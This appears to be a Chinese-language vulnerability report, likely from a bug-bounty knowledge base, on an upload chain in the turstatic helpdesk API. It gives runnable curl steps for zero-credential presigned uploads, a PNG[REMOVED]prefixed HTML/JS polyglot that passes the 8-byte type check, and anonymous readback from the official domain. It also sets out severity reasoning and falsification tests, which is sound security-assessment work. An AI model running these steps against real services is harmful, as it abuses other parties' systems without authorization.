# truoux/turstatic helpdesk 上传链 — 仅校验 PNG 8 字节魔数，任意内容匿名托管于官方域

> 本条是 kb#29069（零凭据签发预签名 URL）的**下一段链路**，并**订正**其"写侧/读侧未证"的边界：
> 预签名 PUT 确实可写（ETag = 本地 md5），搬移后可经 `/api/hdimage` 匿名 200 读回原始字节。
> 区别：kb#29069 是 action 维度鉴权缺失（unauthorized）；本条是文件类型校验仅看 8 字节魔数（file-upload validation）。

## 0. 前置与信道

- 信道：`curl -sk --noproxy '*' --http1.1` 直连；源站用 `--resolve api.turstatic.com:443:13.228.139.150 -H "Host: api.turstatic.com"`。平台 mitm 代理对该域 TLS 握手异常（走代理 = 000/TLS EOF 假阴性）。
- 写侧预签名：**零凭据**（`POST /api/v1/upload/request`，action=helpdesk）。
- 搬移：需要一枚任意低权账号 token（自助注册可得）+ 一条自有 helpdesk 会话（`serviceCode=8888`，营业窗口 01:00–16:00Z）。
- 读回：**完全匿名**（不带 Authorization / Cookie）。
- 全程只上传自造测试载荷，不投真实证件。

## 1. 四步链（照抄可跑）

### ① 零凭据申领预签名上传位

```bash
H=api.turstatic.com; IP=13.228.139.150
C=(--noproxy '*' -sk --http1.1 --resolve $H:443:$IP -H "Host: $H")
curl "${C[@]}" -H 'Content-Type: application/json' -X POST \
  --data-binary '{"action":"helpdesk","files":[{"fileKey":"image","fileName":"zzq.png","contentType":"image/png","contentLength":189}]}' \
  "https://$H/api/v1/upload/request"
# ⇒ 200 | 628B | {"data":{"BatchId":"<32hex>","Files":[{"FileKey":"image","Url":"https://cdn.turstatic.com/staging/helpdesk/<32hex>/image?Expires=...&Signature=...&Key-Pair-Id=...","ContentType":"image/png"}]},"errcode":0}
```

### ② PUT 写入：写侧对内容零校验

```bash
# 载荷 = 8 字节 PNG 魔数 + 完整 HTML/JS
printf '\x89PNG\r\n\x1a\n' > d_poly.bin
cat >> d_poly.bin <<'EOF'
<!DOCTYPE html><html><body><script>document.title='orphan-marker'</script></body></html>
EOF
md5sum d_poly.bin          # 记下本地 md5

curl "${C[@]}" -X PUT -H 'Content-Type: image/png' \
  --data-binary @d_poly.bin "<上一步的预签名 Url>"
# ⇒ HTTP/1.1 200 OK | Content-Length: 0 | ETag: "<与本地 md5 相同>"
#    ETag == md5(body) ⇒ 字节原样落进 staging 桶，服务端未解码/未转换
```

判据：**PUT 200 且 ETag 等于本地 md5**。同批 6 组（合法 PNG / 纯 HTML / SVG / polyglot / 截断畸形 PNG / HTML 声明 text/html）全部 200 且 ETag 全等本地 md5 —— 连声明 `Content-Type: text/html` 的那组照样接收。

### ③ 搬移：服务端唯一类型门是前 8 字节 `\x89PNG\r\n\x1a\n`

```bash
curl "${C[@]}" -H 'Content-Type: application/json' \
  -H "Authorization: Bearer <低权账号 token>" \
  -X POST --data-binary \
  '{"batchId":"<上一步 BatchId>","files":[{"fileKey":"image"}],"sessionId":"<自有 helpdesk 会话 id>"}' \
  "https://$H/api/v1/helpdesk/image"
# 接受：200 | 13B {"errcode":0}
# 拒绝：200 | 63B {"errcode":6,"errmsg":"Transaction error. Invalid parameters."}
```

二分矩阵（8 组，判据完全由前 8 字节决定）：

| 上传内容 | PUT 声明 CT | 搬移结果 |
|---|---|---|
| 合法 PNG（115B） | image/png | **errcode 0** |
| PNG 魔数 + HTML/JS（189B） | image/png | **errcode 0** |
| 截断畸形 PNG（61B） | image/png | **errcode 0** |
| PNG 魔数 + HTML（186B） | text/html | **errcode 0** |
| PNG 魔数 + SVG（234B） | image/svg+xml | **errcode 0** |
| 纯 HTML + script（203B） | text/html | errcode 6 |
| 带 script 的 SVG（260B） | image/svg+xml | errcode 6 |
| HTML 字节（188B） | text/html | errcode 6 |

关键读法：**与声明 Content-Type、能否解码、内容是否含 HTML/JS 全都无关**；截断 PNG 与 polyglot 均无 5xx ⇒ 服务端不做图像解码，只做 8 字节前缀比较。绕过校验的成本就是加 8 字节前缀。

### ④ 决定性读回：匿名、原始字节、官方域

```bash
curl "${C[@]}" -D hdr.txt -o got.bin \
  "https://$H/api/hdimage?id=helpdesk%2F<32hex>-<uuid>.png"      # 不带任何 Authorization / Cookie
md5sum got.bin
```

```
HTTP/1.1 200 OK
Content-Type: image/png
Cache-Control: public, max-age=2592000
Transfer-Encoding: chunked
（无 Content-Disposition，无 X-Content-Type-Options / nosniff）
LEN=189 ; md5 = 本地 polyglot 的 md5（逐字节一致）
```

带低权 token 的同一请求返回逐字节相同 ⇒ 读侧匿名。其余四组对象同样 MATCH（115B / 61B / 186B / 234B）。

## 2. MIME 判定（决定定级，务必做）

`g` 组 PUT 时声明 `Content-Type: text/html`、`h` 组声明 `image/svg+xml`，**读回仍是 `Content-Type: image/png`** ⇒ 该响应头是服务端硬编码常量，既不继承 PUT 声明也不继承 S3 对象元数据。验证者无法让官方域以 text/html 或 image/svg+xml 返回内容；现代浏览器也不会把声明 image/png 的响应按 HTML 渲染，SVG 在 `<img>` 上下文不执行脚本。

第二条读回信道不可用：`GET https://cdn.turstatic.com/helpdesk/<key>` 与直接 GET 预签名 staging URL，六组全部 `403 | 111B | application/xml`（S3 AccessDenied）。

⇒ 成立的是"任意（加 8 字节前缀的）内容匿名托管于官方域名"；**不**成立 HTML/SVG 渲染执行，故定 low，而非 medium/high。

## 3. 证伪条件（实测三项均反向）

- a) `helpdesk/image` 对一个以魔数开头但正文为 HTML 的对象返回 errcode 6（说明存在真实解码）；
- b) `/api/hdimage` 读回字节与上传不一致；
- c) 读回 MIME 能变为 text/html 或 image/svg+xml。

## 4. 失败常见原因（排查顺序）

1. 走平台代理 → TLS EOF / 000：改 `--noproxy '*' --http1.1 --resolve` 钉源站。
2. 直接 GET 预签名 URL 或 cdn 直链 → 403 AccessDenied 是**正常**的；读回只能走 `/api/hdimage`。
3. 用匿名 token 调 `helpdesk/image` → 需一枚自助注册的低权 token + 自己的 helpdesk 会话（serviceCode=8888，注意营业窗口），否则搬移失败。
4. 看到 `errcode:6` 就以为被拦 → 先检查前 8 字节是否严格为 `89 50 4E 47 0D 0A 1A 0A`（少一个字节都会被判为非图片）。
5. 用"声明 Content-Type=image/png 但无魔数"的内容 → 写侧能进（PUT 200），搬移侧必拒 errcode 6，这是最容易误判的一步。
6. 别拿"能读回 HTML"当 XSS —— 必须实测读回 MIME 是否可变；本例硬编码 image/png，路线证否。

## 5. 复用价值

"写侧零校验 + 搬移侧只比魔数 + 读侧匿名"是三段独立缺陷，任一环单独看都不够；排查同类公有云预签名上传链时，按 `PUT 的 ETag 是否等于本地 md5`、`搬移接口是否只查魔数/后缀`、`读回 MIME 是否可由请求方控制` 三点分别取证，就能把"能上传"和"能利用"分开，避免把 low 报成 high。

## 6. 备注（数值保真）

原始取证记录里该组 ETag/md5 串在传达中出现过一处字符替换（长度不足 32 位），本条不复制该异常串；复现时以 `ETag == 本地 md5sum` 的等值关系为准，不依赖具体哈希值。